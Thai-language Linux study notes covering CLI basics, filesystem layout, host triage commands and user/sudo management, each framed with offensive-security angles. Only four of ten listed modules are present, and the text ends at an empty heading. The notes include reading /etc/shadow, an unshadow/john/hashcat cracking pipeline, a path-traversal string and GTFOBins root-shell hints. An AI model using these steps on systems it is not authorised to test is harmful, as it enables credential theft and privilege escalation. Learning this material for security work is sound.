# 🐧 Linux Fundamentals & CLI Architecture

> **Phase:** `Phase A — Core Foundations` | **Tags:** `#linux` `#foundations` `#cli` `#sysadmin`  
> **Status:** ✅ Completed | **Focus:** Linux Command Line, Filesystem, Permissions & Daemons

---

## 📑 Core Modules Overview

- [x] [Module 01: ปรัชญา Linux & เริ่มต้น CLI](#module-01-linux-cli-philosophy--navigation)
- [x] [Module 02: โครงสร้าง Filesystem Hierarchy](#module-02-linux-filesystem-hierarchy)
- [x] [Module 03: การใช้ man, --help และการแก้ปัญหา](#module-03-system-manuals--troubleshooting)
- [x] [Module 04: Users, Groups & สิทธิ์ Sudo](#module-04-user-privileges--sudoers-architecture)
- [x] [Module 05: Package Management (apt, dpkg, git, pip)](#module-05-package-management--tool-installations)
- [x] [Module 06: ควบคุม Systemd Services](#module-06-systemd-services--daemon-management)
- [x] [Module 07: Process Management & Signals](#module-07-process-monitoring--signal-handling)
- [x] [Module 08: Web Server & curl](#module-08-lightweight-web-services--http-querying)
- [x] [Module 09: คีย์ลัด Terminal และเทคนิคคำสั่ง](#module-09-terminal-productive-workflows--aliases)
- [x] [Module 10: การวิเคราะห์และกู้คืนเมื่อระบบพัง](#module-10-system-diagnostic-breakdown--recovery)

---

## Module 01: Linux CLI Philosophy & Navigation
- **Status:** ✅ Completed
- **Core Concept:** ทำไมแฮกเกอร์ถึงใช้ Linux? (Open-source, ควบคุมระดับ Kernel, น้ำหนักเบา, Automate ผ่าน CLI ได้ 100%)

### 📝 Key Notes & Mindset
- Linux ไม่ใช่แค่ OS เดียว แต่คือ **Kernel** ที่ถูกนำมาแจกจ่ายเป็น Distributions (Distros) เช่น Debian, Kali, Ubuntu, Arch
- วิศวกรความปลอดภัยใช้ CLI เพราะรวดเร็ว, ใช้ทรัพยากรน้อย, และสามารถส่ง Output จากคำสั่งหนึ่งต่อไปยังอีกคำสั่งหนึ่งผ่าน Pipe (`|`) ได้

### 💻 Essential Commands
```bash
# ตรวจสอบตัวตนผู้ใช้งานปัจจุบัน
whoami

# ตรวจสอบไดเรกทอรีปัจจุบัน (Print Working Directory)
pwd

# สำรวจรายชื่อไฟล์และไดเรกทอรี (Directory Listing)
ls                              # แสดงเฉพาะชื่อไฟล์และโฟลเดอร์ทั่วไป (ซ่อน Hidden Files)
ls -l                           # แสดงรายละเอียดเต็มยศ (Long Format: สิทธิ์, เจ้าของ, ขนาด, เวลา) แต่ยังซ่อน Hidden Files
ls -la                          # แสดงรายละเอียดเต็มยศ + เปิดเผย Hidden Files ทั้งหมด (-a = all เช่น .bashrc, .ssh)

# สลับไปยังไดเรกทอรีที่ต้องการ
cd /etc

# ถอยกลับไปยัง Parent Directory 1 ระดับ (Relative Path)
cd ..

# ทางลัดนำทางด่วน (Navigation Shortcuts)
cd ../..       # ถอยกลับ 2 ระดับรวดเดียว
cd -           # สลับกลับไปยังไดเรกทอรีล่าสุดที่เพิ่งจากมา (เสมือนปุ่ม Back)
cd ~           # กลับสู่ Home Directory ทันที (หรือพิมพ์แค่ cd เปล่าๆ)

# ตรวจสอบเวอร์ชันของ Kernel และสถาปัตยกรรมระบบ
uname -a

# ล้างหน้าจอ Terminal (หรือกด Ctrl + L)
clear
```

### 🧠 Feynman Takeaway & Reflection
#### 💡 แก่นความคิดและกลไกสำคัญ (Core Mental Models)
1. **สัจธรรมของ Linux และการตัดทิ้ง GUI:** Linux เป็นทั้ง Kernel และสถาปัตยกรรมระบบปฏิบัติการที่เน้นความเร็วและประสิทธิภาพระดับฮาร์ดแวร์ การตัดการพึ่งพา Graphical User Interface (GUI) แล้วควบคุมผ่าน Command Line Interface (CLI) 100% ทำให้ใช้ทรัพยากรน้อย ปราศจาก Overhead และสามารถควบคุมเครื่องเซิร์ฟเวอร์จากระยะไกลผ่าน SSH ได้อย่างสมบูรณ์แบบ
2. **สถาปัตยกรรมอำนาจและการนำทาง (Terminal Situational Awareness):** การรู้ตัวตน (`whoami`), ตำแหน่งที่ยืนอยู่ (`pwd`), รายละเอียดสเปกเคอร์เนลและสถาปัตยกรรมของเครื่อง (`uname -a`) คือก้าวแรกของการประเมินสถานการณ์ ไม่ว่าจะในฐานะผู้ดูแลระบบหรือแฮกเกอร์ที่เพิ่งเจาะเข้าระบบได้สำเร็จ

#### ⚠️ กับดักทางเทคนิคและข้อควรระวัง (Gotchas & Pitfalls)
1. การทำงานบน Linux CLI มีความเป็น Case-sensitive สูงมาก (ตัวพิมพ์เล็ก-ใหญ่มีผลต่างกันโดยสิ้นเชิง)
2. สัญลักษณ์ `..` (Parent Directory) สำคัญมาก เพราะเป็นรากฐานของช่องโหว่ Directory Traversal (`../../../../etc/passwd`) ในสาย Web App Pentest
3. **กายวิภาคของคำสั่ง `ls`: `plain` vs `-l` vs `-la`:**
   - `ls` เดี่ยวๆ: แสดงเฉพาะชื่อไฟล์ทั่วไป ไม่บอกขนาด ไม่บอกสิทธิ์ และไม่เห็นไฟล์ซ่อน (Dotfiles)
   - `ls -l` (Long Listing): แสดงรายละเอียดโครงสร้าง 7 คอลัมน์ (Permissions, Links, Owner, Group, Size, Timestamp, Name) แต่ยังคงซ่อนไฟล์ดอต
   - `ls -la`: ผนวกแฟล็ก `-a` เพื่อเปิดเผยไฟล์คอนฟิกซ่อนทั้งหมด (เช่น `.bashrc`, `.ssh`, `.env`) ซึ่งเป็นขุมทรัพย์สำคัญของสาย OffSec ในการค้นหา Credentials

---

## Module 02: Linux Filesystem Hierarchy
- **Status:** ✅ Completed
- **Core Concept:** ผ่าโครงสร้างระบบไฟล์ของ Linux ทุกสิ่งทุกอย่างใน Linux คือ 'ไฟล์' (Everything is a file — แม้กระทั่ง Hardware, Process, และ Network Socket)

### 📝 Directory Hierarchy Reference
| Directory | Purpose / Typical Contents | OffSec Relevance |
| :--- | :--- | :--- |
| `/` | Root ของระบบไฟล์ทั้งหมด (จุดเริ่มต้นของทุก Path) | ฐานทัพหลักของระบบ ทุกการโจมตีต้องเข้าใจ Absolute Path จากจุดนี้ |
| `/bin`, `/usr/bin` | เก็บ Binary คำสั่งมาตรฐานของระบบ (`ls`, `cat`, `grep`, `bash`) | แหล่งหา Living off the Land Binaries (LOLBins) เพื่อหลบเลี่ยงการตรวจจับ |
| `/sbin`, `/usr/sbin` | เก็บ Binary สำหรับผู้ดูแลระบบ (System Admin binaries: `iptables`, `fdisk`) | คำสั่งสำหรับบริหารจัดการและยกระดับสิทธิ์ |
| `/etc` | เก็บไฟล์การตั้งค่าระบบ (Configuration files) | ขุมทรัพย์ข้อมูลลับ: Password hashes (`/etc/shadow`), รายชื่อผู้ใช้ (`/etc/passwd`), คอนฟิกเน็ตเวิร์ก |
| `/home` | พื้นที่จัดเก็บไฟล์ส่วนตัวของ User ทั่วไป (`/home/username`) | จุดล่าไฟล์ Credential, กุญแจ SSH (`~/.ssh`), และประวัติคำสั่ง `.bash_history` |
| `/root` | Home directory ของผู้ใช้สิทธิ์สูงสุด (Root user) | Crown Jewel — เป้าหมายสุดท้ายของการยึดครองระบบ |
| `/boot` | ไฟล์ Bootloader, Kernel Images (`vmlinuz`), GRUB config | ส่องเวอร์ชัน Kernel หาช่องโหว่ หรือทำ Bootkit / แก้ไขพารามิเตอร์ Boot |
| `/dev` | เก็บ Device files ของฮาร์ดแวร์ (`/dev/sda`, `/dev/urandom`, `/dev/null`) | อ้างอิง Raw Disk, สร้าง Payload จาก Random Byte, หรือทิ้ง Output ด้วย `> /dev/null 2>&1` |
| `/lib`, `/lib64`, `/usr/lib` | Shared Libraries (`.so`) ที่ Binary ต่าง ๆ ต้องใช้รัน | จุดโจมตีประเภท Shared Object Hijacking / LD_PRELOAD Privilege Escalation |
| `/mnt` | จุดเมานต์ชั่วคราวสำหรับไดรฟ์ภายนอกหรือ Network Shares (NFS, SMB) | ขุมทรัพย์หา Backup Files ที่ไม่ได้เข้ารหัส หรือ NFS Share ที่หลละหลวม (`no_root_squash`) |
| `/media` | จุดเมานต์อัตโนมัติสำหรับ Removable Media (USB Thumbdrive, External SSD) | ตรวจสอบสื่อบันทึกข้อมูลภายนอกที่เสียบคาไว้, เป้าหมายขโมยข้อมูล (Data Exfiltration) |
| `/opt` | เก็บซอฟต์แวร์บุคคลที่สาม (Third-party Add-on Software / Standalone Apps) | แหล่งส่องหา Custom Tools, ซอฟต์แวร์เฉพาะทางขององค์กรที่มีช่องโหว่ หรือ Hardcoded Secrets |
| `/srv` | เก็บข้อมูลสำหรับ Service ที่ระบบให้บริการ (Site-specific data: Web, FTP) | ส่องหา Source Code ของ Web App, ฐานข้อมูล หรือ Assets ที่ระบบแชร์ออกมาภายนอก |
| `/tmp` | เก็บไฟล์ชั่วคราว ทุกคนเขียนได้ (`rwxrwxrwt` - Sticky Bit) | พื้นที่ยอดนิยมสำหรับดร็อป Exploit, Reverse Shell Payloads, และ Compile โค้ด |
| `/usr`, `/usr/share` | แหล่งรวม Binary รอง, คู่มือ (`man`), และ Shared Data Assets | บน Kali นี่คือคลังเครื่องมือ: Wordlists (`/usr/share/wordlists`), Nmap Scripts, Web Shells |
| `/var` | ข้อมูลที่เปลี่ยนแปลงตลอดเวลา: Logs (`/var/log`), Spool, Web Root (`/var/www/html`) | แหล่งวิเคราะห์ Log แกะรอย/ลบร่องรอย และจุดวาง Web Shell บนเว็บเซิร์ฟเวอร์ |
| `/proc`, `/sys` | Virtual Filesystem ใน RAM ส่องดูสถานะ Kernel, ฮาร์ดแวร์ และ Processes | อ่านข้อมูลระบบสด: `/proc/version`, `/proc/cmdline`, ส่อง Process Memory ผ่าน `/proc/<PID>/` |
| `/run` | เก็บสถานะ Runtime ชั่วคราวตั้งแต่เปิดเครื่อง (PID files, UNIX Domain Sockets) | สำรวจ Active Sockets และ IPC (Inter-Process Communication) เพื่อหาช่องทาง Lateral Movement |

### 💻 Essential Commands
```bash
# สำรวจไดเรกทอรีราก
cd /
ls -la

# ดูโครงสร้างแบบต้นไม้ (เจาะลึก 1 ระดับ)
tree -L 1 /

# สำรวจซอฟต์แวร์เพิ่มเติมและจุดเมานต์ระบบ (Third-party, Mounts, Removable)
ls -la /opt                     # สำรวจโฟลเดอร์ซอฟต์แวร์เสริม (มักพบเครื่องมือเฉพาะของเป้าหมาย)
ls -la /mnt                     # สำรวจไดรฟ์หรือ Network Shares ที่เมานต์ไว้
ls -la /media                   # สำรวจ Flash Drive / Removable Media ที่เชื่อมต่ออยู่

# สร้างโฟลเดอร์ทดลองพร้อมโฟลเดอร์ย่อย
mkdir -p ~/lab/test_dir

# สร้างไฟล์เปล่า
touch ~/lab/test_dir/note.txt

# อ่านเนื้อหาในไฟล์ออกมาแสดงผลบน Terminal (Concatenate)
cat ~/lab/test_dir/note.txt
cat -n /etc/issue               # แสดงเนื้อหาพร้อมกำกับหมายเลขบรรทัด (-n)
cat /etc/os-release             # เปิดอ่านข้อมูล OS ประจำเครื่อง (Reconnaissance พื้นฐาน)

# สำรวจการตั้งค่าเครือข่ายใน /etc (Network Configuration)
# ข้อควรจำ: /etc/network เป็น Directory (หากพิมพ์ cat /etc/network ระบบจะแจ้งว่า "Is a directory")
cat /etc/network/interfaces     # เปิดอ่านไฟล์กำหนดค่า IP / Network Interfaces ในเครื่อง Debian/Kali
cat /etc/resolv.conf            # เปิดอ่านการตั้งค่า DNS Nameserver ที่เครื่องใช้อยู่
cat /etc/hosts                  # เปิดอ่านรายการจับคู่ IP กับ Domain ภายในเครื่อง (Local Hostname)

# ย้ายและเปลี่ยนชื่อไฟล์
mv ~/lab/test_dir/note.txt ~/lab/test_dir/targets.txt

# คัดลอกไฟล์
cp ~/lab/test_dir/targets.txt ~/lab/targets_backup.txt

# ลบไฟล์และโฟลเดอร์แบบ Recursive Force
rm -rf ~/lab/test_dir

# ตรวจสอบตำแหน่ง Binary ของคำสั่งใน Filesystem (ค้นหาตามตัวแปร $PATH)
which ls                        # ผลลัพธ์: /usr/bin/ls (พิสูจน์ว่าคำสั่งคือไฟล์ binary ในระบบไฟล์)
which cat                       # ผลลัพธ์: /usr/bin/cat

# สร้างผู้ใช้งานใหม่ในระบบ (สังเกตการสร้างโฟลเดอร์ใน /home และเขียนข้อมูลลง /etc/passwd)
sudo adduser newuser
```

### 🧠 Feynman Takeaway & Reflection
#### 💡 แก่นความคิดและกลไกสำคัญ (Core Mental Models)
1. **ปรัชญา "Everything is a file":** ทุกสิ่งทุกอย่างในระบบปฏิบัติการ Linux ถูกแสดงผลและควบคุมในรูปของไฟล์ ไม่ว่าจะเป็นอุปกรณ์ฮาร์ดแวร์ใน `/dev`, ข้อมูลโปรเซสและเคอร์เนลใน `/proc`, หรือการตั้งค่าคอนฟิกใน `/etc` แม้กระทั่งการสร้างผู้ใช้ใหม่ด้วย `adduser` เบื้องหลังก็คือการสร้างไดเรกทอรีบ้านใน `/home/<user>` และเขียนข้อความบรรทัดใหม่ต่อท้ายไฟล์ `/etc/passwd`
2. **คำสั่งไม่มีเวทมนตร์ (Executable Binaries & Filesystem):** คำสั่งมาตรฐานที่เราพิมพ์ลงใน Terminal เช่น `ls` หรือ `cat` แท้จริงแล้วไม่ใช่คำสั่งในอากาศ แต่เป็นไฟล์โปรแกรมคอมไพล์แล้ว (Executable Binary) ที่เก็บอยู่ในไดเรกทอรี `/bin` หรือ `/usr/bin` ซึ่งระบบจะค้นหาและโหลดมาประมวลผลตามเส้นทางที่กำหนดไว้ในตัวแปร `$PATH`

#### ⚠️ กับดักทางเทคนิคและข้อควรระวัง (Gotchas & Pitfalls)
1. การทดลอง `cd /bin` แล้วใช้ `sudo cp ls newls` ทำให้เราเรียกใช้ `newls` แทน `ls` ได้ทันที — ในสาย Offensive Security นี่คือแนวคิดของ **Binary Renaming / LOLBins / Persistence** เพื่อหลบเลี่ยงการตรวจจับ
2. การเรียกใช้คำสั่งจะวิ่งค้นหาตามโฟลเดอร์ในตัวแปร `$PATH` (ตรวจสอบตำแหน่งจริงของคำสั่งได้ด้วย `which`)
3. โฟลเดอร์ `/etc/network` เป็น Directory ไม่ใช่ไฟล์ การจะอ่านคอนฟิกต้องระบุไฟล์เจาะจง เช่น `cat /etc/network/interfaces`

---

## Module 03: System Manuals & Troubleshooting
- **Status:** ✅ Completed
- **Core Concept:** การหาตัวช่วยเมื่อจำคำสั่งหรือ Flag ไม่ได้ แฮกเกอร์ตัวจริงไม่ได้จำทุกตัวอักษร แต่ 'ค้นหาคู่มือเป็นในเสี้ยววินาที'

### 📝 Key Notes & Mindset
- `man` คือคู่มือทางการที่สมบูรณ์ที่สุด แบ่งเป็น Sections:
  - Section 1: User Commands (`man 1 ls`)
  - Section 5: File Formats (`man 5 passwd`)
  - Section 8: System Administration (`man 8 useradd`)
- เมื่อไม่มี `man` ให้ลอง `--help` หรือ `-h` สำหรับ Quick Option Cheatsheet
- การอ่านคู่มือคำสั่ง `ps` (`man ps`): ตัวอย่างคลาสสิกของคำสั่งที่มี 2 ไวยากรณ์ คือ Unix/POSIX Style (มีขีด เช่น `ps -ef`) และ BSD Style (ไม่มีขีด เช่น `ps aux`)
- **OffSec Situational Awareness:** คำสั่งสำรวจระบบเบื้องต้นที่รวมอยู่ในบทนี้ ไม่ใช่แค่คำสั่งจำทั่วไป แต่คือชุดคำสั่ง **"Initial Triage Checklist"** ที่แฮกเกอร์ใช้สำรวจเครื่องเหยื่อทันทีที่ได้ Initial Shell (ใคร, ที่ไหน, รันอะไร, มีใครเฝ้าจออยู่, มีพอร์ตไหนเปิดภายใน)

### 💻 Essential Commands
```bash
# เปิดคู่มือฉบับเต็มของคำสั่ง (กด q ออก, กด / เพื่อพิมพ์ค้นหาคำ)
man ls

# ดูคำอธิบายสั้น ๆ บรรทัดเดียวว่าคำสั่งนี้คืออะไร
whatis nmap

# ค้นหาคำสั่งที่เกี่ยวข้องจากคำค้นหา (เมื่อนึกชื่อคำสั่งไม่ออก)
apropos "network"

# แสดงคำอธิบายตัวเลือก (Option Cheatsheet) แบบละเอียดในหน้าจอ
ls --help
id -h 2>&1 | head -n 5          # ตัวอย่างการใช้ Flag ย่อ -h

# ดู Path ของ Binary ที่ถูกเรียกใช้งานจริงตาม $PATH
which python3

# แสดงตำแหน่งทั้ง Binary, Source Code และ Man page
whereis bash

# ตรวจสอบว่าเป็น Built-in ของ Shell หรือ External Binary
type cd
type ls

# ตรวจสอบ User ID (UID), Group ID (GID) และกลุ่มที่สังกัด
id

# แสดงรายชื่อผู้ใช้ที่กำลังล็อกอินอยู่ในระบบขณะนี้
who

# แสดงชื่อเครื่องของระบบคอมพิวเตอร์ปัจจุบัน
hostname

# ตรวจสอบสถาปัตยกรรมและเวอร์ชัน Kernel
uname
uname -r                        # แสดงรุ่น Kernel Release (สำคัญมากในการหา Kernel Exploit)
uname -a                        # แสดงข้อมูลระบบแบบสมบูรณ์

# สำรวจเครือข่ายและ Network Interface (เปรียบเทียบคำสั่งเก่า vs ใหม่)
ifconfig                        # ตรวจสอบ IP Address (คำสั่งคลาสสิกจากชุด net-tools)
ip a                            # ตรวจสอบ IP Address (คำสั่งมาตรฐานสมัยใหม่จากชุด iproute2)

# สำรวจพอร์ตและเซอร์วิสที่เปิดรับการเชื่อมต่อ (Listening Ports)
netstat -tulpn                  # ตรวจสอบพอร์ต (คำสั่งคลาสสิก)
ss -tulpn                       # Socket Statistics (คำสั่งมาตรฐานสมัยใหม่)

# แสดงโครงสร้าง Block Devices (ฮาร์ดดิสก์, SSD, พาร์ติชัน, จุดเมานต์)
lsblk

# แสดงรายการอุปกรณ์ USB ทั้งหมดที่เชื่อมต่อกับเครื่อง
lsusb

# แสดงไฟล์ทั้งหมดที่กำลังถูกเปิดใช้งาน (List Open Files)
lsof

# แสดงตัวแปรสภาพแวดล้อมทั้งหมด (Environment Variables)
env

# ตรวจสอบ Process ที่กำลังทำงานในระบบ (Process Status)
ps                              # ดู Process ที่รันอยู่ใน Terminal Session ปัจจุบัน
ps aux                          # ส่องทุก Process ในระบบแบบละเอียด (BSD Style)
ps -ef                          # ส่องทุก Process พร้อมระบุ Parent PID (PPID) (Unix Style)
```

### 🧠 Feynman Takeaway & Reflection
#### 💡 แก่นความคิดและกลไกสำคัญ (Core Mental Models)
1. **สัญลักษณ์แห่งอำนาจบน Terminal (`$` vs `#`):** อักขระตัวสุดท้ายของ Shell Prompt สะท้อนระดับสิทธิ์ในการควบคุมเครื่องอย่างชัดเจน เครื่องหมาย `$` บ่งบอกถึงผู้ใช้ธรรมดา (Standard User) ที่มีขอบเขตจำกัด ขณะที่เครื่องหมาย `#` บ่งบอกถึง `root` ผู้ถือครองสิทธิ์เด็ดขาดสูงสุดในการอ่าน เขียน และสั่งการระบบ
2. **ศาสตร์แห่ง Host Situational Awareness (60 วินาทีแรกหลังเจาะระบบ):** แฮกเกอร์และผู้ดูแลระบบไม่ได้จำคำสั่งทุกตัวในโลก แต่มีความชำนาญในการเปิดคู่มือ (`man`, `whatis`, `apropos`) และใช้ชุดคำสั่งตรวจจับสภาพแวดล้อม (`uname -r`, `id`, `ip a`, `ss`, `env`, `ps`) เพื่อทำความเข้าใจสภาพแวดล้อมและค้นหาช่องโหว่ของเป้าหมายในทันที

#### ⚠️ กับดักทางเทคนิคและข้อควรระวัง (Gotchas & Pitfalls)
1. คำสั่งสำรวจสถานะเครื่องคือ "ขุมทรัพย์ข่าวกรอง": `uname -r` ใช้หาช่องโหว่ Kernel เพื่อยกระดับสิทธิ์, `id` ส่องว่าอยู่ในกลุ่มที่แอบมีสิทธิ์พิเศษไหม, `ss -tulpn` ส่องหาเซอร์วิสภายในเครื่องที่แอบรันอยู่ (เช่น Database ที่ไม่เปิดให้โลกภายนอกเห็น), และ `env` ส่องหา Credentials / API Keys ที่แอดมินลืมทิ้งไว้
2. ในวงการลินุกซ์กำลังเปลี่ยนผ่านจากคำสั่งยุคเก่าสู่ยุคใหม่: `ifconfig` $\rightarrow$ `ip a` และ `netstat` $\rightarrow$ `ss` โดยคำสั่งใหม่ทำงานเร็วกว่าและเป็นมาตรฐานปัจจุบัน แต่ข้อสอบและระบบ Enterprise เก่า ๆ ยังคงมีให้ใช้ทั้งสองแบบ
3. คำสั่งตรวจสอบอุปกรณ์ USB สะกดว่า `lsusb` (ย่อมาจาก List USB)

---

## Module 04: User Privileges & Sudoers Architecture
- **Status:** ✅ Completed
- **Core Concept:** สถาปัตยกรรมสิทธิ์ผู้ใช้งาน (Access Control): Root (UID 0) คือพระเจ้า การบริหารจัดการ Users, Groups และกลไกยกระดับสิทธิ์ผ่าน `sudo`

### 📝 Key Notes & Mindset
- ข้อมูลผู้ใช้เก็บใน `/etc/passwd` (อ่านได้ทุกคน) และ Hash รหัสผ่านเก็บใน `/etc/shadow` (อ่านได้เฉพาะ root)
- การให้สิทธิ์คำสั่งแบบไม่ถามรหัสผ่าน (NOPASSWD) ใน `/etc/sudoers` คือช่องโหว่ Privilege Escalation อันดับต้น ๆ

### 💻 Essential Commands
```bash
# ดู UID, GID และ Groups ของ User ปัจจุบัน
id

# แสดงรายชื่อกลุ่มทั้งหมดที่สังกัดอยู่ (Group Memberships)
groups
groups operator1                # ตรวจสอบกลุ่มที่ User อื่นสังกัดอยู่

# ตรวจสอบรายชื่อผู้ใช้งานและโครงสร้างสิทธิ์ทั้งหมดในระบบ (อ่านได้ทุกคน)
cat /etc/passwd

# ตรวจสอบรายชื่อกลุ่มและสมาชิกในแต่ละกลุ่มทั้งหมดในระบบ (อ่านได้ทุกคน)
cat /etc/group

# ตรวจสอบโครงสร้างไฟล์จัดเก็บ Hash รหัสผ่าน (ต้องใช้สิทธิ์ sudo / root เท่านั้นในการเปิดอ่าน)
sudo cat /etc/shadow

# สร้าง User ใหม่แบบ Interactive Wizard (สร้าง Home dir, ถามรหัสผ่าน และข้อมูลผู้ใช้ให้อัตโนมัติ)
sudo adduser operator1

# สร้าง User ใหม่ระดับ Low-level Command (ต้องระบุ Flag สร้าง Home dir และ Default Shell เอง)
sudo useradd -m operator1               # สร้าง User พร้อมสร้าง Home Directory (-m = create home)
sudo useradd -m -s /bin/bash operator1  # สร้าง User พร้อม Home Directory และกำหนด Default Shell

# ตั้งรหัสผ่านหรือเปลี่ยนรหัสผ่านให้ User
sudo passwd operator1

# สร้างกลุ่มผู้ใช้งานใหม่ในระบบ (บันทึกข้อมูลกลุ่มลงใน /etc/group)
sudo groupadd secops

# แก้ไขข้อมูลผู้ใช้ (User Modify: เพิ่ม User เข้ากลุ่มรอง -aG = append to supplementary group)
sudo usermod -aG sudo operator1
sudo usermod --shell /bin/bash operator1 # แก้ไข Default Shell ประจำตัวผู้ใช้ (-s หรือ --shell)
sudo usermod -l newname oldname         # เปลี่ยนชื่อบัญชี Login ใหม่ (-l <ชื่อใหม่> <ชื่อเดิม>)
sudo usermod -L operator1               # สั่งล็อคบัญชีผู้ใช้ (Lock: ใส่ ! ใน /etc/shadow)
sudo usermod -U operator1               # สั่งปลดล็อคบัญชีผู้ใช้ (Unlock: เอา ! ออกจาก /etc/shadow)

# ถอดผู้ใช้งานออกจากกลุ่ม (Remove User from Group: -d <ชื่อผู้ใช้> <ชื่อกลุ่ม>)
sudo gpasswd -d operator1 secops

# สลับเป็น Root เต็มรูปแบบ (เมื่อไม่ระบุชื่อ User ระบบจะ Default เป็น root เสมอ)
sudo su -                       # สลับเป็น root ผ่าน sudo (หรือใช้ su - หากรู้รหัสผ่าน root)

# สลับไปยัง User อื่น (เครื่องหมาย - เพื่อโหลด Environment และ Home ของ User นั้น)
su - operator1

# ออกจาก Session ของผู้ใช้ที่สลับมา เพื่อกลับสู่ผู้ใช้เดิม (หรือกด Ctrl + D)
exit

# ตรวจสอบสิทธิ์ sudo ที่ตัวเองสามารถรันได้ (หัวใจของ Privilege Escalation Recon)
sudo -l

# แก้ไขไฟล์กำหนดสิทธิ์ sudo อย่างปลอดภัย (visudo มี Syntax Check ป้องกันระบบล็อคตาย)
sudo visudo

# ลบ User พร้อมลบ Home Directory ทิ้งทั้งหมด
sudo userdel -r operator1

# ลบกลุ่มผู้ใช้งานออกจากระบบ
sudo groupdel secops
```

- **ผ่าโครงสร้าง 7 ฟิลด์ของ `/etc/passwd` (`username:password:UID:GID:GECOS:home_dir:shell`):** เมื่อใช้ `cat /etc/passwd` เช่น `user:x:1000:1000:User Name,,,:/home/user:/bin/bash`
  - `user` (Username): ชื่อบัญชีสำหรับล็อกอิน
  - `x` (Password Field): รหัสผ่านถูกแยกไปเก็บที่ `/etc/shadow` (ในอดีตเคยเก็บ Hash ไว้ที่นี่โดยตรง แต่ `/etc/passwd` เป็น `644` World-readable จึงเสี่ยงถูก Dump ไป Crack — หากฟิลด์นี้ไม่ใช่ `x` แต่เป็น Hash หรือว่างเปล่า ถือเป็นช่องโหว่ระดับ Critical)
  - `1000` (UID): หมายเลขระบุตัวตน (`0` = root เสมอ, `1–999` = System/Daemon Accounts, `1000+` = Regular Users)
  - `1000` (GID): หมายเลขกลุ่มหลัก (Primary Group) ตรงกับ `/etc/group`
  - `GECOS` (`User Name,,,`): ข้อมูลทั่วไป (Full Name, Room, Phone) คั่นด้วยคอมม่า
  - `/home/user` (Home Directory): ไดเรกทอรีตั้งต้นเมื่อล็อกอิน
  - `/bin/bash` (Default Shell): Shell เริ่มต้น — หากเป็น `/usr/sbin/nologin` หรือ `/bin/false` จะห้าม Interactive Login (ใช้กับบัญชีระบบ)
- **ผ่าโครงสร้าง 9 ฟิลด์ของ `/etc/shadow` (`username:password:lastchanged:min:max:warn:inactive:expire:reserved`):** เปิดดูด้วย `sudo cat /etc/shadow`
  - `username`: ชื่อบัญชีผู้ใช้ (ตรงกับ `/etc/passwd`)
  - `password` (Hash Field):
    - **`!` (Exclamation Mark):** บัญชีถูกล็อค (Account Locked / Password Disabled) มักพบใน System daemons (`bin:!:...`) หรือบัญชีที่ยังไม่ตั้งรหัสผ่าน
    - **`*` (Asterisk):** ปิดการใช้งานรหัสผ่านเช่นเดียวกับ `!`
    - **`!$6$...` หรือ `!*`:** บัญชีเคยมีรหัสผ่านแต่ถูกสั่งล็อคชั่วคราว (เช่น `sudo passwd -l <user>`) โดยแปะ `!` หน้า Hash เพื่อไม่ให้ตรงกับการคำนวณใด ๆ แต่ยังเก็บ Hash เดิมไว้ปลดล็อคได้
    - **สตริง Hash (`$id$salt$hash`):** `$id$` ระบุอัลกอริทึม (`$1$` = MD5, `$2a$`/`$2y$` = Blowfish, `$5$` = SHA-256, `$6$` = SHA-512 มาตรฐานยอดนิยม, `$y$` = yescrypt มาตรฐานใหม่ใน Debian 12/Kali ป้องกัน GPU Cracking) · `salt` = ข้อความสุ่มกัน Rainbow Tables · `hash` = ค่าผลลัพธ์สุดท้าย
    - **เว้นว่างระหว่าง `:`:** ไม่มีรหัสผ่าน ใครก็ล็อกอินได้ทันที (ช่องโหว่รุนแรง)
  - `lastchanged`: วันที่เปลี่ยนรหัสผ่านล่าสุด (นับเป็นวันจาก Unix Epoch: 1 ม.ค. 1970)
  - `min` / `max` / `warn`: จำนวนวันขั้นต่ำก่อนเปลี่ยนใหม่ (`0` = เปลี่ยนได้ทันที) / อายุสูงสุดของรหัสผ่าน (`99999` = ไม่หมดอายุ) / วันแจ้งเตือนล่วงหน้า (มาตรฐาน `7` วัน)
  - `inactive` / `expire` / `reserved`: วันผ่อนผันหลังหมดอายุก่อนระงับสิทธิ์ถาวร / วันหมดอายุบัญชีถาวร (จาก Unix Epoch) / ฟิลด์สำรอง
  - *(มุมมอง OffSec)*: เมื่อได้ทั้ง `/etc/passwd` และ `/etc/shadow` จะรวมไฟล์ด้วย `unshadow /etc/passwd /etc/shadow > unshadowed.txt` แล้วส่งต่อให้ `john` หรือ `hashcat -m 1800` (SHA-512) เพื่อทำ Offline Cracking
- **การจัดการบัญชีผู้ใช้, การสลับสิทธิ์ และ `/etc/sudoers`:**
  - **`adduser` vs `useradd`:** `adduser` เป็น High-level Script ที่สร้าง Home Directory และถามรหัสผ่านอัตโนมัติแบบ Interactive ส่วน `useradd` เป็น Low-level Binary หากไม่ใส่ `-m` จะไม่สร้าง Home ให้ (`No directory, logging in with HOME=/`)
  - **`usermod -aG`:** การเพิ่มเข้ากลุ่มเสริมต้องใช้ `-a` (append) คู่กับ `-G` เสมอ หากใส่แค่ `-G` จะลบผู้ใช้ออกจากกลุ่มเสริมเดิมทั้งหมด
  - **`su` (Switch User):** `su -` (ไม่ระบุชื่อ) ถือว่าสลับเป็น `root` (`su - root`) · `su user` สลับแค่ตัวตนแต่ค้าง Environment เดิม ส่วน `su - user` โหลด Login Shell (`$PATH`, `$HOME`) ใหม่ทั้งหมด · กด `Ctrl + D` (EOF) หรือพิมพ์ `exit` เพื่อกลับบัญชีเดิม
  - **กฎลำดับไวยากรณ์ (Standard vs GNU Permutation):** มาตรฐานสากลตาม `man` คือ `คำสั่ง [Options] <Target>` (เช่น `usermod --shell /bin/bash user`) — แม้ GNU `getopt` บน Linux จะอนุโลมให้วาง Flag ข้างหลังได้ แต่ระบบ Unix อื่น ๆ (macOS, BSD, BusyBox) จะ Error
  - **สถาปัตยกรรม `/etc/sudoers` และ `visudo`:** ห้ามแก้ไขด้วย Editor ทั่วไปเพราะหากผิด Syntax ระบบ `sudo` จะล็อคตายทันที ต้องใช้ `sudo visudo` (ตรวจ Syntax + File Locking) — โครงสร้าง 4 ส่วนคือ `who where=(as_whom) what` (เช่น `%sudo ALL=(ALL:ALL) ALL` โดย `%` นำหน้าคือกลุ่ม) จุดเสี่ยงวิกฤตคือ `NOPASSWD:` (รันด้วยสิทธิ์ Root ได้โดยไม่ต้องใส่รหัส) ซึ่งตรวจเจอได้ด้วย `sudo -l` แล้วนำไปหาวิธี Spawn Root Shell บน **GTFOBins**

### 🧠 Feynman Takeaway & Reflection
